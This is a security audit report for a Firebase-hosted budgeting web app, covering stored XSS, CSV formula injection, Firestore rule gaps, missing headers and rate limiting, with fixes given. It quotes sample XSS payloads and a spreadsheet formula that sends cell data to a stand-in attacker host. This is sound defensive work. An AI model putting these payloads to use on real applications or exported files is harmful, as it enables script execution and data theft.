# Security Audit

**Audited:** 2026-12-19 at commit `b77ae49` · **Remediated:** 2026-12-19 (Phase 2)

> **Status: the XSS and CSV-injection findings below are FIXED.** They are retained in full because the reasoning — particularly *why* `esc()` was unsafe in a JS context — is the reason the fix takes the shape it does. See "Remediation" under each. Open items are marked.

No secret values are reproduced here.

---

## Summary

The systemic weakness is **stored XSS**. The app renders user-controlled strings into `innerHTML` in roughly fifteen places and applies its `esc()` helper to only about half of them. Because every string round-trips through Firestore, an injected payload is persistent and re-executes on every load, in a page where `window.db` and `window.auth` are globals and no CSP exists.

Firestore rules are **correctly scoped** — complete path coverage, owner-gated, no wildcard, no cross-user path. That part is well built. What the rules do not do is validate shape or size, which turns a cost/integrity problem into the delivery mechanism for the XSS findings.

**The Firebase API key in client code is not a vulnerability.** It is a public project identifier, designed to ship in browsers. It is listed below only to pre-empt it being re-raised.

---

## Remediation summary (Phase 2)

| ID | Status |
|---|---|
| SEC-1 · unescaped category names | ✅ fixed — all 6 sinks escaped; shared `public/safe.js` |
| SEC-2 · `esc()` in a JS context | ✅ fixed — inline `onclick` replaced with bound listeners |
| SEC-3 · CSV import preview | ✅ fixed — preview and error text escaped |
| SEC-4 · onboarding XSS | ✅ fixed — `safe.js` loaded by `category-setup.html` |
| SEC-5 · CSV formula injection | ✅ fixed — `csvCell()`; 6 regression tests |
| XSS-7 · unvalidated `color` | ✅ fixed — `safeColor()` rejects non-hex |
| FS-2 · legacy paths writable | ✅ fixed — legacy rules deleted with the migration |
| FS-2 · no type/shape validation | ✅ fixed (Phase 3) — rules enforce type, enum, range, length, `hasOnly`. ⚠ **not executed**, see below |
| HDR-1 · no security headers | ⬜ open — Phase 3 |
| DEP-1 · no SRI on Plotly | ⬜ open — Phase 3 |
| RL-1 · no App Check | ⬜ open — **requires Console access (owner)** |

A lint rule (`scripts/check-syntax.mjs`) now fails the build on raw interpolation of user-controlled data into `innerHTML`, so SEC-1/3/4 cannot silently regress.

---

## Confirmed findings

### HIGH

**XSS-1 — Category names rendered unescaped in six paths.**
`app.js:2929` (detail badge), `:3854` (monthly breakdown), `:3925` and `:3945` (insight cards), `:4051` (yearly table), `:4398` (pie legend, in both the `title` attribute and the text).
Category names are user-set with only a non-empty check (`app.js:1195`). A category named `<img src=x onerror=…>` executes on every dashboard load and can read or exfiltrate the full transaction history, write arbitrary Firestore data, or call `updatePassword`.
*Fix: wrap in `esc()`; prefer `textContent` at `:4051` and `:3854`.*

**XSS-2 — `esc()` output injected into an `onclick` JS string literal.**
`app.js:4767`:
```js
onclick="openRenameAccount('${acct.id}','${esc(acct.name).replace(/'/g,"\\'")}')"
```
`esc()` converts `'` to `&#39;`, so the following `.replace(/'/g, ...)` matches nothing and is dead code. The HTML parser then decodes `&#39;` back to `'` *before* the JS is parsed, re-introducing the quote inside the string literal. An account named `');alert(1);//` yields executable JS.
Note the span directly above on `:4765` is correctly escaped — this is a context-confusion bug, not a missing-escape bug. `esc()` is an HTML-*text* escaper and is not safe in a JS context.
*Fix: drop the inline handler and use `addEventListener` with the name in the closure — the same function already does this correctly at `:4773`.*

**XSS-3 — Category name in an `onchange` attribute with an incomplete hand-rolled escaper.**
`app.js:1529-1531`. `safeName` escapes only backslash and single quote; it does not escape `"` or `<`, and the attribute is delimited by `"`. A category named `" onfocus="alert(1)" x="` breaks out of the attribute.

**XSS-4 — Same bug in onboarding, with no escaping at all.**
`category-setup.js:280, 282, 284`. `cat.name` is raw in the text context and only single-quote-escaped in the attribute context. `category-setup.js` has no access to `esc()` — it is defined in `app.js` and never shared.

**XSS-5 — CSV import preview renders imported fields raw.**
`app.js:1104-1106`. `r.category` and `r.description` come straight from `parseCSV` with no filtering. **This is the only vector where a third party supplies the payload** — a user importing a CSV from a bank, a shared budget file, or a file an attacker sent them gets script execution *before* any import is committed. Highest realism of any finding here.
`app.js:1152` additionally interpolates raw Firestore error text into `innerHTML`.

### MEDIUM

**XSS-6 — NLP preview renders free text raw.** `app.js:1966-1972` and the duplicate at `:2105-2111`; also `:1827`. `tx.note` is the user's raw sentence with amounts stripped — `nlp.js:207-227` performs regex removal only, no sanitisation. Self-XSS in isolation; escalates when chained with XSS-5.

**XSS-7 — Category `color` rendered unescaped into `style=` and SVG attributes.** `app.js:2564`, `:3263`, `:3447-3463`, `:3854`, `:4397`. The colour picker constrains the value, but the Firestore rules do not, so any value written via the SDK is rendered raw and a `"` terminates the attribute. *Fix: validate `/^#[0-9a-fA-F]{6}$/` on read.*

**CSVI-1 — CSV export does not neutralise formula injection.** `app.js:499-511`. `tx.category` is written completely raw — unquoted and unescaped. A category named `=HYPERLINK("https://evil.tld?x="&A1,"Total")` executes when the export is opened in Excel, LibreOffice, or Sheets. `tx.description` is quoted, which prevents field breakout but **does not prevent formula execution** — spreadsheets evaluate `"=1+1"` after parsing quotes. An unquoted category containing a comma also corrupts the column layout.
The victim is whoever opens the file — the user, an accountant, a spouse. `=IMPORTXML`/`=WEBSERVICE` variants exfiltrate adjacent cells.
*Fix:*
```js
const safe = v => { const s = String(v ?? '');
  const t = /^[=+\-@\t\r]/.test(s) ? "'" + s : s;
  return '"' + t.replace(/"/g, '""') + '"'; };
```

**FS-2 — Firestore rules validate no field type, shape, or size.** Every rule is a bare `allow read, write: if isOwner(userId)`. This does **not** permit cross-user access — the blast radius is the attacker's own subtree. What it does enable: unbounded writes of ~1 MiB documents billed to the project owner (see RL-1); and writing `amount`, `category`, `color`, or `description` as arbitrary strings, which is how the XSS sinks above get weaponised past the UI's own constraints.

**DEP-1 — Plotly loaded from CDN with no SRI.** `index.html:28` (full ~3.5 MB build, eager, render-blocking) and `app.js:4152` (a second `plotly-basic` build, dynamically injected). Neither has `integrity`/`crossorigin`. A `cdn.plot.ly` compromise means full script execution in a page holding `window.auth` and `window.db`, with no CSP to constrain it. `sw.js:45` explicitly bypasses the SW cache for this host, so there is no cached-copy mitigation.
*Fix: add SRI, or self-host under `public/` — which also lets the SW cache it. Note the `app.js:4152` path is dead code (see ARCHITECTURE.md) and can simply be deleted.*

**HDR-1 — No security headers.** `firebase.json` sets only `Cache-Control`. Missing: `Content-Security-Policy` (the significant one — nothing constrains script sources, so every XSS finding executes unimpeded), `X-Frame-Options`/`frame-ancestors` (clickjacking against delete-account and change-password), `X-Content-Type-Options`, `Referrer-Policy`, `Permissions-Policy`. HSTS is already supplied by Firebase Hosting.
*Caveat: a strict CSP will break the app as written — `index.html:17` and `:106` are inline scripts and there are dozens of `onclick` handlers, so `unsafe-inline` is required until those are removed.*

**RL-1 — No write throttling; cost amplification.** No client-side rate limiting on any Firestore write, no cap on CSV import rows, and **Firebase App Check is not configured anywhere**. Signup is open and free, so an authenticated user can script unbounded maximum-size writes billed to the project owner. Live `onSnapshot` listeners mean read costs scale with the document count the same attacker controls. Auth endpoints *are* rate-limited by Firebase (`auth/too-many-requests` is handled at `auth.js:10`).
*Fix, in priority order: enable App Check; set a billing budget and alert; add size/shape limits to rules; cap import rows.*

**IV-3 — ✅ FIXED (Phase 3).** Was: category and description had no length or character limits (`app.js:1195-1196` checked non-empty only). Now bounded at 64 / 500 chars in both `domain.js` and `firestore.rules`, with control characters stripped.

Original finding: This is the delivery mechanism for XSS-1/3/4; capping lengths narrows the surface even before the escaping is fixed. Mirror the limits in rules so the client check cannot be bypassed.

### LOW

| ID | Finding | Location |
|---|---|---|
| AU-2 | 6-char password minimum; the strength meter is advisory and never blocks submission | `auth.js:91`, `app.js:715` |
| AU-3 | No Firebase account deletion (`deleteUser` is never called); in-app account delete orphans `categories`/`settings` | `app.js:4875-4897` |
| AU-4 | 5-second auth-timeout fallback can redirect a valid session to landing. **Fails closed** — an availability bug, not a bypass | `firebase-deploy.yml:134-143` |
| SEC-3 | `firebase-config.js` is still reachable in git history (added `30e79f8`, removed `0817ebb`) | git history |
| ~~IV-1~~ | ✅ **fixed (Phase 3)** — all amount paths use `Domain.validateAmount`: Infinity/NaN/trailing garbage rejected, bounded 0.01…1e12, rounded to 2dp | `public/domain.js` |
| ~~IV-2~~ | ✅ **fixed (Phase 3)** — `Domain.isRealDate()` rejects rollover dates; year bounded 1970–2200 | `public/domain.js` |
| ~~IV-4~~ | ✅ **fixed (Phase 2)** — `splitCsvLine()` honours RFC-4180 quoting | `app.js` |
| DEP-2 | Firebase SDK 10.8.0 is several versions behind. SRI is not applicable to ES-module imports; `gstatic.com` is a first-party Google origin and materially lower-risk than a community CDN | generated config |
| ~~LOG-1~~ | ✅ **fixed (Phase 3)** — removed with the migration; `public/log.js` redacts passwords, tokens, keys and emails before anything reaches the console | `public/log.js` |
| LOG-2 | ◐ **partial** — CSV now reports structured per-row reasons rather than raw text; other `alert()` sites still surface `e.message` | `app.js` |

---

## Explicitly not vulnerabilities

Recorded so these are not re-raised in a future review.

- **Firebase API key in client code.** A public project identifier, not a credential. It grants nothing on its own; authorisation comes entirely from Firestore rules plus Auth tokens. Routing it through `secrets.VITE_FIREBASE_*` in CI adds build complexity for no security benefit. **SEC-3's severity is Low for the same reason** — only public-by-design values were ever committed; no service account or private key. History rewriting is not warranted.
- **`.gitignore` coverage.** Clean. `git ls-files | grep -iE 'env|config'` returns nothing tracked.
- **Firestore rule path coverage.** Complete and correctly scoped. No cross-user path, no over-broad wildcard, and the top-level `users/{userId}` document is correctly not writable.
- **Password-change reauthentication.** Correctly implemented at `app.js:722-726`.
- **`esc()` correctness.** Correct for HTML text context; covers `& < > " '` and replaces `&` first. The defects are inconsistent *application* and misuse in JS/attribute contexts.
- **CI secret handling.** Minimal permissions, `push`-only trigger (no `pull_request_target`, so no fork-PR exfiltration), no secret echoing.
- **Auth brute force.** Handled by Firebase; mapped in both error tables.

---

## Requires runtime verification

Not auditable from the repository — confirm in the Firebase Console before treating the audit as complete:

- Auth **authorised domains** list
- Whether **App Check** is enforced (RL-1 depends on this)
- Identity Platform **password policy** and email-enumeration protection
- Whether a **billing budget and alert** exist (RL-1)

---

## Remediation priority

1. **Escape every `innerHTML` sink** (XSS-1 → XSS-7) and add length caps (IV-3). Highest impact, lowest risk to make.
2. **Fix CSV export formula injection** (CSVI-1) — a few lines, and the only finding whose victim may be a third party.
3. **Enable App Check and set a billing budget** (RL-1) — the only finding with direct financial cost.
4. **Add shape/size validation to Firestore rules** (FS-2).
5. **Add security headers** (HDR-1), starting permissive, then remove inline handlers and tighten to a nonce-based CSP.
6. **Add SRI to, or self-host, Plotly** (DEP-1).
